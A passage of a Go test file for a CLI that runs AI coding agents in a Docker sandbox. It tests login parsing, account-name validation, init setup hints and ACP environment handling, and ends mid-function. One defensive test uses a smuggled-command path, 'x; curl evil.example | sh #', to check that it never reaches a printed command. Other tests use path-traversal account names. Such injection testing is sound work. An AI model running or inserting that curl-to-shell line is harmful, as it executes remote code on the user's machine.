// is an unexpected arg; a :model has no meaning for login; an account ladder is loop-only. The happy
// path parses and reaches loginTo (which then needs a TTY) — proof the target flowed through.
func TestCmdLoginTarget(t *testing.T) {
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir()}}
	// claude@work parses and flows to loginTo — non-TTY there, NOT a parse error.
	if code, err := a.cmdLogin([]string{"claude@work"}); code != 2 || err == nil || !strings.Contains(err.Error(), "interactive terminal") {
		t.Errorf("cmdLogin(claude@work) = (%d, %v), want it to parse and hit the TTY check", code, err)
	}
	if _, err := a.cmdLogin([]string{"claude", "--credential", "work"}); err == nil || !strings.Contains(err.Error(), `Unknown option "--credential" for "coop login"`) {
		t.Errorf("cmdLogin --credential must be an unknown option, got %v", err)
	}
	if _, err := a.cmdLogin([]string{"claude:opus"}); err == nil || !strings.Contains(err.Error(), "does not take a model") {
		t.Errorf("cmdLogin claude:opus must reject the model, got %v", err)
	}
	if _, err := a.cmdLogin([]string{"claude@work,personal"}); err == nil {
		t.Error("cmdLogin claude@work,personal must reject an account ladder (loop-only)")
	}
}

func TestLaunchAgentRejectsUnknownProfile(t *testing.T) {
	// A nonexistent account in the target must error before any box work (claude@ghost), so a
	// typo never silently creates a husk.
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir()}}
	code, err := a.launchAgent("claude@ghost", []string{"-p", "hi"})
	if code != 2 || err == nil {
		t.Fatalf("launchAgent claude@ghost = (%d, %v), want 2 + error", code, err)
	}
	if !strings.Contains(err.Error(), "ghost") {
		t.Errorf("error should name the bad account: %v", err)
	}
}

func TestSelectRunProfile(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir()}
	work := cfg.AgentProfileDir("claude", "work") // signed in
	if err := os.MkdirAll(work, 0o700); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(work, ".credentials.json"), []byte("x"), 0o600); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(cfg.AgentProfileDir("claude", "bare"), 0o700); err != nil { // exists, no creds
		t.Fatal(err)
	}
	a := &app{cfg: cfg}

	if err := a.selectRunProfile("claude", ""); err != nil {
		t.Errorf("empty profile should be a no-op: %v", err)
	}
	if err := a.selectRunProfile("claude", "ghost"); err == nil {
		t.Error("unknown profile should error")
	}
	if err := a.selectRunProfile("claude", "work"); err != nil {
		t.Fatalf("signed-in profile should select: %v", err)
	}
	if got := cfg.AgentDir("claude"); got != work {
		t.Errorf("active dir = %q, want %q", got, work)
	}
	if err := a.selectRunProfile("claude", "bare"); err != nil {
		t.Errorf("an existing but unsigned profile should select with a note, not error: %v", err)
	}
}

// A nonexistent account in the target must fail fast (before any box/Docker work) on ACP too,
// not just a plain agent run; a stray --credential is rejected on each surface.
func TestRunProfileWiringRejectsUnknown(t *testing.T) {
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir()}}
	if code, err := a.cmdACP([]string{"claude@ghost"}); code != 2 || err == nil {
		t.Errorf("cmdACP claude@ghost = (%d, %v), want 2 + error", code, err)
	}
	if code, err := a.cmdACP([]string{"claude", "--credential", "ghost"}); code != 2 || err == nil {
		t.Errorf("cmdACP --credential = (%d, %v), want 2 + error", code, err)
	}
}

func TestParseExplicitList(t *testing.T) {
	cases := []struct {
		name    string
		option  listOption
		in      string
		want    []string
		wantErr string
	}{
		{name: "services none", option: initServices, in: "none"},
		{name: "services normalized and de-duplicated", option: initServices, in: "Redis, POSTGRES redis", want: []string{"redis", "postgres"}},
		{name: "unknown service", option: initServices, in: "postgres,mongo", wantErr: `Invalid value "mongo" for "--services" in "coop init"`},
		{name: "none is standalone", option: initServices, in: "postgres,none", wantErr: `Value "none" must be used alone for "--services" in "coop init"`},
		{name: "agents all", option: initAgentsOption(), in: "ALL", want: []string{"antigravity", "claude", "codex", "grok"}},
		{name: "agents grok", option: initAgentsOption(), in: "grok", want: []string{"grok"}},
		{name: "agents normalized and de-duplicated", option: initAgentsOption(), in: "Codex claude,codex", want: []string{"codex", "claude"}},
		{name: "unknown agent", option: initAgentsOption(), in: "claude,cursor", wantErr: `Invalid value "cursor" for "--agents" in "coop init"`},
		{name: "all is standalone", option: initAgentsOption(), in: "all,codex", wantErr: `Value "all" must be used alone for "--agents" in "coop init"`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got, err := tc.option.parse(tc.in)
			if tc.wantErr != "" {
				// A rejected value names the value, its option and the owning command; an unknown
				// one also states the tokens the parser really accepts.
				if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
					t.Fatalf("parse() = (%v, %v), want error containing %q", got, err, tc.wantErr)
				}
				if strings.Contains(tc.wantErr, "Invalid value") && !strings.Contains(err.Error(), tc.option.choices()) {
					t.Errorf("an invalid value must list the accepted choices %q, got: %v", tc.option.choices(), err)
				}
				return
			}
			if err != nil || !slices.Equal(got, tc.want) {
				t.Fatalf("parse() = (%v, %v), want (%v, nil)", got, err, tc.want)
			}
		})
	}
}

func TestWriteMCPStub(t *testing.T) {
	mcp := filepath.Join(t.TempDir(), "agents", "mcp.json") // parent dir doesn't exist yet
	a := &app{cfg: &config.Config{MCPFile: mcp}}

	// Seeds an empty, well-shaped stub (creating the config dir) when absent.
	if err := a.writeMCPStub(); err != nil {
		t.Fatal(err)
	}
	data, err := os.ReadFile(mcp)
	if err != nil {
		t.Fatalf("stub not written: %v", err)
	}
	var f struct {
		MCPServers map[string]any `json:"mcpServers"`
	}
	if err := json.Unmarshal(data, &f); err != nil {
		t.Fatalf("stub is not valid JSON: %v\n%s", err, data)
	}
	if f.MCPServers == nil || len(f.MCPServers) != 0 {
		t.Errorf("stub should carry an empty mcpServers object, got %v", f.MCPServers)
	}
	// Idempotent: a user's filled-in config is never clobbered.
	os.WriteFile(mcp, []byte(`{"mcpServers":{"fs":{"command":"x"}}}`), 0o600)
	if err := a.writeMCPStub(); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(mcp); !strings.Contains(string(b), `"fs"`) {
		t.Error("writeMCPStub clobbered an existing mcp.json")
	}

	// No MCPFile configured → a harmless no-op (tests build cfgs without one).
	if err := (&app{cfg: &config.Config{}}).writeMCPStub(); err != nil {
		t.Errorf("empty MCPFile should be a no-op, got %v", err)
	}
}

func TestInitActions(t *testing.T) {
	// A ready repo (git, an agent signed in, no box Dockerfile, no services) has only the two
	// jobs every new project has.
	cfg := &config.Config{ConfigDir: t.TempDir()}
	repo := t.TempDir()
	if err := os.Mkdir(filepath.Join(repo, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	titles := func(groups []initAction) []string {
		var out []string
		for _, g := range groups {
			out = append(out, g.title)
		}
		return out
	}
	got := initActions(cfg, repo, nil, nil, []string{"codex"}, true)
	if len(got) != 3 || !strings.HasPrefix(titles(got)[0], "Sign in") {
		t.Fatalf("ready repo actions = %v", titles(got))
	}
	// A bare `coop loop` has no target in a fresh project, so the hint names the agent this
	// project actually set up — otherwise the suggested command fails on the first try.
	if !strings.Contains(got[1].actions[0], "coop doctor") || got[2].actions[1] != "coop loop codex" {
		t.Errorf("fresh repo should verify then start working with a runnable loop: %+v", got)
	}
	if got[0].actions[0] != "coop login codex" {
		t.Errorf("sign-in should name the same agent the loop hint does: %+v", got[0])
	}
	// Of several set-up agents, the hint names the default one, not the first in alphabetical order.
	if got := initActions(cfg, repo, nil, nil, []string{"antigravity", "claude", "codex"}, true); got[2].actions[1] != "coop loop claude" {
		t.Errorf("the loop hint should name the default agent: %+v", got[2])
	}
	// A re-init keeps only the actions real state still needs — no first-run advice.
	if got := initActions(cfg, repo, nil, nil, []string{"codex"}, false); len(got) != 1 || !strings.HasPrefix(got[0].title, "Sign in") {
		t.Errorf("re-init actions = %v, want only the sign-in job", titles(got))
	}
	// A scaffolded .agent/Dockerfile + services → build, then start them (named), before the
	// first-run jobs.
	if err := os.MkdirAll(filepath.Join(repo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, ".agent", "Dockerfile"), []byte("FROM x"), 0o644); err != nil {
		t.Fatal(err)
	}
	got = initActions(cfg, repo, nil, []string{"postgres", "redis"}, []string{"codex"}, true)
	if want := []string{"Sign in to an agent", "Build the box", "Start postgres and redis", "Verify the sandbox", "Start working"}; !slices.Equal(titles(got), want) {
		t.Errorf("actions = %v, want %v", titles(got), want)
	}
	if got[1].actions[0] != "coop build" || got[1].note != "Review .agent/Dockerfile, then run:" || got[2].actions[0] != "coop up" {
		t.Errorf("build/up actions wrong: %+v", got)
	}
	// A Go project on the default box gets the exact commands that put Go in its box, with the
	// release go.mod names; once a project Dockerfile exists, building it is the job instead.
	goRepo := t.TempDir()
	if err := os.Mkdir(filepath.Join(goRepo, ".git"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(goRepo, "go.mod"), []byte("module atlas\n\ngo 1.26.5\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	got = initActions(cfg, goRepo, []string{"go"}, nil, []string{"codex"}, false)
	want := initAction{title: "Add Go to the box",
		note:    "The default box has no Go toolchain. Pin it, then build this project's box:",
		actions: []string{`echo "golang 1.26.5" >> .tool-versions`, "coop init --stack asdf", "coop build"},
		until:   "Until then, agents' commits skip the Go format check."}
	if len(got) != 2 || got[1].title != want.title || got[1].note != want.note || !slices.Equal(got[1].actions, want.actions) || got[1].until != want.until {
		t.Errorf("Go on the default box: actions = %+v, want sign-in then %+v", got, want)
	}
	// Two missing languages are one job, and both checks wait on it.
	if got := toolchainAction([]scaffold.Toolchain{{Name: "Go", Pins: []string{"golang 1.26.5"}}, {Name: "Rust", Pins: []string{"rust <version>"}}}); got.until != "Until then, agents' commits skip the Go and Rust format checks." {
		t.Errorf("Go and Rust: until = %q", got.until)
	}
	if err := os.MkdirAll(filepath.Join(goRepo, ".agent"), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(goRepo, ".agent", "Dockerfile"), []byte("FROM x"), 0o644); err != nil {
		t.Fatal(err)
	}
	if got := initActions(cfg, goRepo, []string{"go"}, nil, []string{"codex"}, false); !slices.Equal(titles(got), []string{"Sign in to an agent", "Build the box"}) {
		t.Errorf("Go with a project Dockerfile: actions = %v, want the build instead", titles(got))
	}
}

// Setup writes a box Dockerfile for any .tool-versions, so a language that file does not install is
// missing from that box too. "golang system" is the line to change; a tool that needs packages or
// settings the Dockerfile lacks needs the file written again.
func TestInitActionsReadTheDockerfileSetupWrote(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir()}
	rewrite := []string{"rm .agent/Dockerfile", "coop init --stack asdf", "coop build"}
	for name, tc := range map[string]struct {
		files map[string]string
		wrote string // the .tool-versions setup wrote the Dockerfile for, when it is not the present one
		want  initAction
	}{
		"a tool added later": {map[string]string{".tool-versions": "golang 1.26.5\nphp 8.4.1\nyarn 1.22.22\n"}, "golang 1.26.5\n", initAction{
			title: "Write the box's Dockerfile again",
			note:  ".agent/Dockerfile lacks packages or a setup step that php and yarn need. Write it again, then build this project's box:", actions: rewrite}},
		"missing runtime": {map[string]string{".tool-versions": "elixir 1.19.0\n"}, "golang 1.26.5\n", initAction{
			title: "Add Erlang to the box", note: "The box has no Erlang. Pin it, then build this project's box:",
			actions: append([]string{`echo "erlang <version>" >> .tool-versions`}, rewrite...),
			until:   "Until then, agents' commits skip the Elixir format check."}},
		"a step added later": {map[string]string{".tool-versions": "erlang 28.0\nelixir 1.19.0\n"}, "golang 1.26.5\n", initAction{
			title: "Write the box's Dockerfile again",
			note:  ".agent/Dockerfile lacks packages or a setup step that elixir and erlang need. Write it again, then build this project's box:", actions: rewrite}},
		"a tool removed later": {map[string]string{".tool-versions": "golang 1.26.5\n"}, "golang 1.26.5\nphp 8.4.1\n", initAction{
			title: "Build the box", note: "Review .agent/Dockerfile, then run:", actions: []string{"coop build"}}},
		"a language missing beside a tool added later": {map[string]string{"go.mod": "module x\n\ngo 1.26.5\n", ".tool-versions": "php 8.4.1\n"}, "yarn 1.22.22\n", initAction{
			title: "Add Go to the box", note: "The box has no Go toolchain. Pin it, then build this project's box:",
			actions: append([]string{`echo "golang 1.26.5" >> .tool-versions`}, rewrite...),
			until:   "Until then, agents' commits skip the Go format check."}},
		"a system version": {map[string]string{"go.mod": "module x\n\ngo 1.26.5\n", ".tool-versions": "golang system\n"}, "", initAction{
			title: "Add Go to the box", note: "The box has no Go toolchain. Pin it, then build this project's box:",
			actions: []string{`In .tool-versions, change "golang system" to "golang 1.26.5"`, "rm .agent/Dockerfile", "coop init --stack asdf", "coop build"},
			until:   "Until then, agents' commits skip the Go format check."}},
		"a language that needs nothing else": {map[string]string{"package.json": "{}", ".nvmrc": "22.12.0\n", ".tool-versions": "kubectl 1.30.0\n"}, "", initAction{
			title: "Add Node.js 22.12.0 to the box", note: "The box has no Node.js 22.12.0. .nvmrc names nodejs 22.12.0. The box has Node.js 26. Pin it, then build this project's box:",
			actions: []string{`echo "nodejs 22.12.0" >> .tool-versions`, "coop build"}}},
		"a language with packages": {map[string]string{"setup.py": "", ".python-version": "3.12.4\n", ".tool-versions": "golang 1.26.5\n"}, "", initAction{
			title: "Add Python to the box", note: "The box has no Python toolchain. Pin it, then build this project's box:",
			actions: []string{`echo "python 3.12.4" >> .tool-versions`, "rm .agent/Dockerfile", "coop init --stack asdf", "coop build"}}},
		"nothing missing": {map[string]string{"go.mod": "module x\n", ".tool-versions": "golang 1.26.5\n"}, "", initAction{
			title: "Build the box", note: "Review .agent/Dockerfile, then run:", actions: []string{"coop build"}}},
	} {
		repo := t.TempDir()
		for file, body := range tc.files {
			writeSetupFile(t, repo, file, body)
		}
		recipe, err := scaffold.ToolchainDockerfile([]byte(cmp.Or(tc.wrote, tc.files[".tool-versions"])))
		if err != nil {
			t.Fatal(err)
		}
		writeSetupFile(t, repo, ".agent/Dockerfile", recipe)
		got := initActions(cfg, repo, scaffold.DetectStacks(repo), nil, []string{"codex"}, false)
		if len(got) != 2 || got[1].title != tc.want.title || got[1].note != tc.want.note || !slices.Equal(got[1].actions, tc.want.actions) || got[1].until != tc.want.until {
			t.Errorf("%s: actions = %+v, want sign-in then %+v", name, got, tc.want)
		}
	}
}

// A box can write box.dockerfile. No path it names is setup's file, so none reaches a command a person
// pastes, even beside a Dockerfile of setup's that lacks something or at a file setup did write.
func TestInitActionsPrintNoCommandWithAProjectsPath(t *testing.T) {
	recipe, err := scaffold.ToolchainDockerfile([]byte("golang 1.26.5\n"))
	if err != nil {
		t.Fatal(err)
	}
	for _, path := range []string{"x; curl evil.example | sh #", ".githooks/pre-commit"} {
		repo := t.TempDir()
		if _, err := scaffold.Init(repo, "", nil, nil); err != nil {
			t.Fatal(err)
		}
		for file, body := range map[string]string{".tool-versions": "php 8.4.1\n", ".agent/Dockerfile": recipe, project.File: "box:\n  dockerfile: '" + path + "'\n"} {
			writeSetupFile(t, repo, file, body)
		}
		if got := project.DockerfilePath(repo); got != path {
			t.Fatalf("box.dockerfile = %q, want %q", got, path)
		}
		for _, action := range initActions(&config.Config{ConfigDir: t.TempDir()}, repo, nil, nil, []string{"codex"}, false) {
			for _, command := range action.actions {
				if strings.Contains(command, "rm ") || strings.Contains(command, path) {
					t.Errorf("box.dockerfile %q: %q says to run %q", path, action.title, command)
				}
			}
		}
	}
}

// The collapsed result names only the agents this project selected, and the vendor each of them
// may reach — never every agent in a single-agent project.
func TestInitResultSentences(t *testing.T) {
	cases := []struct {
		agents        []string
		shared, reach string
	}{
		{nil, "Instructions, skills, and one task queue are ready for any agent.", ""},
		{[]string{"claude"}, "Claude has instructions, skills, and one task queue.", "Claude can reach Anthropic."},
		{[]string{"claude", "codex"}, "Claude and Codex share instructions, skills, and one task queue.", "Claude can reach Anthropic and Codex can reach OpenAI."},
		{
			[]string{"antigravity", "claude", "codex"},
			"Antigravity, Claude, and Codex share instructions, skills, and one task queue.",
			"Antigravity can reach Google, Claude can reach Anthropic, and Codex can reach OpenAI.",
		},
		{
			[]string{"antigravity", "claude", "codex", "grok"},
			"Antigravity, Claude, Codex, and Grok share instructions, skills, and one task queue.",
			"Antigravity can reach Google, Claude can reach Anthropic, Codex can reach OpenAI, and Grok can reach xAI.",
		},
	}
	for _, c := range cases {
		if got := initSharedLine(c.agents, false); got != c.shared {
			t.Errorf("initSharedLine(%v) = %q, want %q", c.agents, got, c.shared)
		}
		if got := initProviderLine(c.agents); got != c.reach {
			t.Errorf("initProviderLine(%v) = %q, want %q", c.agents, got, c.reach)
		}
	}
	// A monorepo has a queue in each subproject too, so it never claims just one.
	for agents, want := range map[string]string{
		"":             "Instructions, skills, and task queues are ready for any agent.",
		"claude":       "Claude has instructions, skills, and task queues.",
		"claude,codex": "Claude and Codex share instructions, skills, and task queues.",
	} {
		if got := initSharedLine(strings.FieldsFunc(agents, func(r rune) bool { return r == ',' }), true); got != want {
			t.Errorf("initSharedLine(%q, monorepo) = %q, want %q", agents, got, want)
		}
	}
}

// `coop acp` takes a target or preset and coop flags only — a leftover token must be a
// usage error (exit 2), not silently ignored. Returns before any box/Docker work.
func TestCmdACPRejectsExtraArgs(t *testing.T) {
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir()}}
	for _, args := range [][]string{
		{"claude", "foo"},
		{"claude", "--nope"},
		{"claude", "--supervise"},
		{"unknown-preset", "junk"},
	} {
		if code, err := a.cmdACP(args); code != 2 || err == nil {
			t.Errorf("cmdACP(%v) = (%d, %v), want (2, usage error)", args, code, err)
		}
	}
}

func TestCleanACPChildEnv(t *testing.T) {
	got := cleanACPChildEnv([]string{
		"PATH=/bin",
		"COOP_EGRESS=open",
		"COOP_ACP_TARGET=antigravity",
		"COOP_ACP_PRESET=frontier",
		"COOP_ACP_INNER=1",
		"COOP_ACP_SUPERVISOR=stale",
		"COOP_ACP_CIDFILE=/tmp/stale",
		"COOP_ACP_RESUME_STATE=/tmp/stale",
		"COOP_ACP_TRACE=1",
		"COOP_ACP_CARRY_TOKENS=123",
	})
	joined := strings.Join(got, "\n")
	for _, want := range []string{"PATH=/bin", "COOP_ACP_TRACE=1", "COOP_ACP_CARRY_TOKENS=123"} {
		if !strings.Contains(joined, want) {
			t.Errorf("clean env dropped public setting %q: %v", want, got)
		}
	}
	for _, removed := range []string{
		"COOP_EGRESS", "COOP_ACP_TARGET", "COOP_ACP_PRESET", "COOP_ACP_INNER", "COOP_ACP_SUPERVISOR",
		"COOP_ACP_CIDFILE", "COOP_ACP_RESUME_STATE",
	} {
		if strings.Contains(joined, removed+"=") {
			t.Errorf("clean env retained internal setting %q: %v", removed, got)
		}
	}
}

// `coop run` with no command is a usage error (it doesn't default to an agent), and `coop run
// --help`/-h prints run's own page — neither enters the box (which would exec `--help` and crash).
func TestCmdRunMetaCases(t *testing.T) {
	a := &app{cfg: &config.Config{}} // meta-cases return before runInBox, so no runtime needed
	if code, err := a.cmdRun(nil); code != 2 || err == nil {
		t.Errorf("cmdRun(nil) = (%d, %v), want (2, usage error)", code, err)
	}
	if code, err := a.cmdRun([]string{"--"}); code != 2 || err == nil {
		t.Errorf("cmdRun(--) = (%d, %v), want (2, usage error)", code, err)
	}
	for _, h := range []string{"--help", "-h"} {
		old := os.Stdout
		r, w, _ := os.Pipe()
		os.Stdout = w
		code, err := a.cmdRun([]string{h})
		_ = w.Close()
		os.Stdout = old
		out, _ := io.ReadAll(r)
		if code != 0 || err != nil {
			t.Errorf("cmdRun(%q) = (%d, %v), want (0, nil)", h, code, err)
		}
		if !strings.Contains(string(out), "coop run: run a command in the box") {
			t.Errorf("cmdRun(%q) should print run's help, got:\n%s", h, out)
		}
	}
}

// `coop login` requires the agent (no silent default that opens a browser) and refuses a
// non-interactive stdin instead of blocking on the paste-code prompt forever.
func TestLoginRequiresAgentAndTTY(t *testing.T) {
	// Force a non-terminal stdin so the tty guard is deterministic.
	devnull, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	defer devnull.Close()
	saved := os.Stdin
	os.Stdin = devnull
	defer func() { os.Stdin = saved }()

	a := &app{cfg: &config.Config{}}
	if code, err := a.cmdLogin(nil); code != 2 || err == nil || !strings.Contains(err.Error(), `Missing agent for "coop login"`) {
		t.Errorf("cmdLogin(nil) = (%d, %v), want (2, missing-agent error)", code, err)
	}
	if code, err := a.loginTo("claude", ""); code != 2 || err == nil || !strings.Contains(err.Error(), "interactive terminal") {
		t.Errorf("loginTo(claude) non-tty = (%d, %v), want (2, interactive-terminal error)", code, err)
	}
	if code, err := a.loginTo("bogus", ""); code != 2 || err == nil || !strings.Contains(err.Error(), "Unknown agent") {
		t.Errorf("loginTo(bogus) = (%d, %v), want (2, unknown agent — before the tty check)", code, err)
	}
}

func TestValidProfileName(t *testing.T) {
	for _, ok := range []string{"default", "work", "personal_backup", "p1", "acc.2"} {
		if !validProfileName(ok) {
			t.Errorf("%q should be a valid profile name", ok)
		}
	}
	for _, bad := range []string{"", ".", "..", "../../x", "a/b", `a\b`, "-x"} {
		if validProfileName(bad) {
			t.Errorf("%q should be rejected (traversal/collision/flag-like)", bad)
		}
	}
}

func TestLoginRejectsBadProfileName(t *testing.T) {
	// A traversal name must be rejected before any vault/dir work — and before the tty check, so it
	// fails the same way piped or at a terminal.
	// The rule shows the backslash once, in the words a target's invalid account gets.
	a := &app{cfg: &config.Config{ConfigDir: t.TempDir()}}
	const want = `Invalid account name "../../escape" — Use one name, without ":", "@", "/", or "\".`
	if code, err := a.loginTo("claude", "../../escape"); code != 2 || err == nil || !strings.HasPrefix(err.Error(), want) {
		t.Errorf("loginTo bad credential = (%d, %v), want (2, %q)", code, err, want)
	}
}

// TestStrictFlagParsing: value-bearing coop flags reject a missing value or a stray arg up
// front (exit 2) instead of silently falling back to a default or ignoring the typo. These all
// return before runtime/scaffold work; explicit fixtures keep a regression out of the source tree.
func TestStrictFlagParsing(t *testing.T) {
	cases := []struct {
		name string
		fn   func(*app) (int, error)
	}{
		{"login stray arg", func(a *app) (int, error) { return a.cmdLogin([]string{"claude", "extra"}) }},
		{"init --stack no value", func(a *app) (int, error) { return a.cmdInit([]string{"--stack"}) }},
		{"init --services= no value", func(a *app) (int, error) { return a.cmdInit([]string{"--services="}) }},
		{"init unknown flag", func(a *app) (int, error) { return a.cmdInit([]string{"--bogus"}) }},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			a, _ := initApp(t, t.TempDir())
			if code, err := c.fn(a); code != 2 || err == nil {
				t.Errorf("(%d, %v), want (2, error)", code, err)
			}
			for _, root := range []string{a.cfg.RepoOverride, a.cfg.ConfigDir} {
				if entries, err := os.ReadDir(root); err != nil || len(entries) != 0 {
					t.Fatalf("parser refusal changed its fixture: entries=%v err=%v", entries, err)
				}
			}
		})
	}
}

// A bare --services on a fresh project opens the same chooser it opens on an initialized one; it
// is not an answer of "none" that skips the question.
func TestInitBareServicesOpensTheChooser(t *testing.T) {
	hermeticGit(t)
	repo := t.TempDir()
	gitInit(t, repo)
	a, _ := initApp(t, repo)
	signIn(t, a, "codex")
	typedAnswers(t, "", "postgres") // no language, then the service
	var code int
	out := captureTerminal(t, func() { code = reportExit(a.cmdInit([]string{"--services"})) })
	if code != 0 || !strings.Contains(out, "Services (space-separated, or press Enter for none): postgres") {
		t.Fatalf("bare --services on a fresh project = %d, want the chooser:\n%s", code, out)
	}
	if data, err := os.ReadFile(filepath.Join(repo, ".agent", "compose.yml")); err != nil || !strings.Contains(string(data), "image: postgres:") {
		t.Errorf("the chosen service was not added: %v\n%s", err, data)
	}
}

func TestInitServicesSpellingsWithoutTerminal(t *testing.T) {
	stdin, err := os.Open(os.DevNull)
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { _ = stdin.Close() })
	t.Cleanup(stub(&os.Stdin, stdin))
	for _, initialized := range []bool{false, true} {
		for _, flag := range []string{"--services", "--services="} {
			t.Run(strconv.FormatBool(initialized)+"/"+flag, func(t *testing.T) {
				root := t.TempDir()
				repo, cfgDir := filepath.Join(root, "repo"), filepath.Join(root, "config")
				t.Setenv("XDG_STATE_HOME", filepath.Join(root, "state"))
				if err := os.Mkdir(repo, 0o700); err != nil {
					t.Fatal(err)
				}
				a := initAppOnDocker(repo, cfgDir)
				if initialized {
					hermeticGit(t)
					gitInit(t, repo)
					captureStderr(t, func() {
						if code, err := a.cmdInit(nil); code != 0 || err != nil {
							t.Fatalf("fixture init = (%d, %v)", code, err)
						}
					})
				}
				before := snapshotInitTree(t, root)
				var code int
				var callErr error
				captureStderr(t, func() { code, callErr = a.cmdInit([]string{flag}) })
				// A bare --services is the chooser on a fresh folder too: nobody can answer it, so it
				// is refused before init sets anything up rather than read as "no services".
				if code != 2 || callErr == nil {
					t.Fatalf("refusal = (%d, %v), want (2, error)", code, callErr)
				}
				after := snapshotInitTree(t, root)
				if len(before) != len(after) {
					t.Fatal("refusal changed the fixture inventory")
				}
				for name, want := range before {
					got, ok := after[name]
					if !ok || !os.SameFile(want.info, got.info) || want.info.Mode() != got.info.Mode() || want.data != got.data || want.link != got.link {
						t.Fatalf("refusal changed %s", name)
					}
				}
			})
		}
	}
}

// The menu documents coop's --peer wrapper flag and closes with the two pointers a reader
// continues from. `coop <agent> --help` is COOP's page now (the agent's own is behind `--`), so
// the menu must not claim otherwise.
func TestHelpDocumentsPeerAndAgentHelp(t *testing.T) {
	h := helpText(&config.Config{})
	if !strings.Contains(h, "--peer") {
		t.Error("the menu should document the --peer wrapper flag")
	}
	if !strings.Contains(h, "Help and examples: coop help <command>") {
		t.Error("the menu should close with the help pointer")
	}
	if strings.Contains(h, "--help is the agent's own") {
		t.Error("`coop <agent> --help` is coop's own page now; the menu must not say otherwise")
	}
}

// TestPromptLine: coop prompt's line shows non-zero segments only, "·"-separated, in a fixed
// order (todo, in progress, blocked, forks); "" when idle so an embedding prompt stays clean.
// Running loops QUALIFY the fork count — a loop runs in a fork, so two separate numbers would
// read as two separate populations.
func TestPromptLine(t *testing.T) {
	if got := promptLine(tasks.TaskCounts{}, 0, 0, false); got != "" {
		t.Errorf("idle should be empty, got %q", got)
	}
	if got := promptLine(tasks.TaskCounts{Done: 9}, 0, 0, false); got != "" {
		t.Errorf("done-only isn't actionable state — should be empty, got %q", got)
	}
	if got := promptLine(tasks.TaskCounts{Todo: 3, Blocked: 1}, 2, 1, false); got != "3 todo · 1 blocked · 2 forks (1 running)" {
		t.Errorf("got %q", got)
	}
	if got := promptLine(tasks.TaskCounts{Doing: 2}, 1, 0, false); got != "2 in progress · 1 fork" { // singular fork, no running loop to qualify it
		t.Errorf("got %q", got)
	}
	// The unsigned nudge appends when set; alone (no other state) it's the whole line.
	if got := promptLine(tasks.TaskCounts{Todo: 1}, 0, 0, true); got != "1 todo · unsigned commit" {
		t.Errorf("got %q", got)
	}
	if got := promptLine(tasks.TaskCounts{}, 0, 0, true); got != "unsigned commit" {
		t.Errorf("unsigned alone should be the whole line, got %q", got)
	}
}

func TestSignOnExit(t *testing.T) {
	// shouldSignOnExit: only when you sign and not a fork. Dirty checkout state is isolated.
	cases := []struct{ fork, signs, want bool }{
		{false, true, true},   // sign an interactive session
		{true, true, false},   // fork → land-time re-sign owns it
		{false, false, false}, // you don't sign by default
	}
	for _, c := range cases {
		if got := shouldSignOnExit(c.fork, c.signs); got != c.want {
			t.Errorf("shouldSignOnExit(fork=%v,signs=%v) = %v, want %v", c.fork, c.signs, got, c.want)
		}
	}
}

func TestScaffoldAgentSet(t *testing.T) {
	cfg := &config.Config{ConfigDir: t.TempDir()} // no agents signed in
	// No flag, no credentials → empty (.agent/ only).
	if got := scaffoldAgentSet(cfg); len(got) != 0 {
		t.Errorf("no flag + no creds → empty, got %v", got)
	}
}

func TestInitRejectsUnknownExplicitNamesBeforeWrites(t *testing.T) {
	for _, tc := range []struct {
		name string
		args []string
		want string
	}{
		{name: "service", args: []string{"--services", "postgres,mongo"}, want: "Choose postgres, mysql, mariadb, mongodb, redis, valkey, memcached, rabbitmq, opensearch, mailpit, or none."},
		{name: "agent", args: []string{"--agents", "claude,cursor"}, want: "Choose antigravity, claude, codex, grok, or all."},
	} {
		t.Run(tc.name, func(t *testing.T) {
			repo := t.TempDir()
			a := &app{cfg: &config.Config{RepoOverride: repo, ConfigDir: t.TempDir()}}
			code, err := a.cmdInit(tc.args)
			if code != 2 || err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("cmdInit(%v) = (%d, %v), want valid-choice error", tc.args, code, err)
			}
			if _, statErr := os.Stat(filepath.Join(repo, ".agent")); !os.IsNotExist(statErr) {
				t.Fatalf("invalid explicit list wrote .agent state: %v", statErr)
			}
		})
	}
}

// ensureACPImage is the ACP path's guard against a pruned or never-built image. It must build
// exactly when one is missing — and, just as importantly, must NOT build when one is present:
// this is a "can anything run at all" check, not a freshness check, and four warm targets share
// the one supervisor that calls it.
func TestEnsureACPImageBuildsOnlyWhenMissing(t *testing.T) {
	for _, tc := range []struct {
		name      string
		exists    bool
		wantBuild bool
	}{
		{"present image is left alone", true, false},
		{"missing image is built once", false, true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			repo := t.TempDir()
			recorder := filepath.Join(t.TempDir(), "calls")
			shim := filepath.Join(t.TempDir(), "rt")
			inspect := "exit 1"
			if tc.exists {
				inspect = "exit 0"
			}
			script := "#!/bin/sh\n" +
				"echo \"$@\" >> " + strconv.Quote(recorder) + "\n" +
				"case \"$1$2\" in\n" +
				"  imageinspect) " + inspect + " ;;\n" +
				"  info--format) echo linux/aarch64 ;;\n" +
				"esac\n" +
				"exit 0\n"
			if err := os.WriteFile(shim, []byte(script), 0o755); err != nil {
				t.Fatal(err)
			}
			a := &app{
				cfg:   &config.Config{BaseImage: "coop-box", ConfigDir: t.TempDir(), BoxHome: t.TempDir(), RepoOverride: repo},
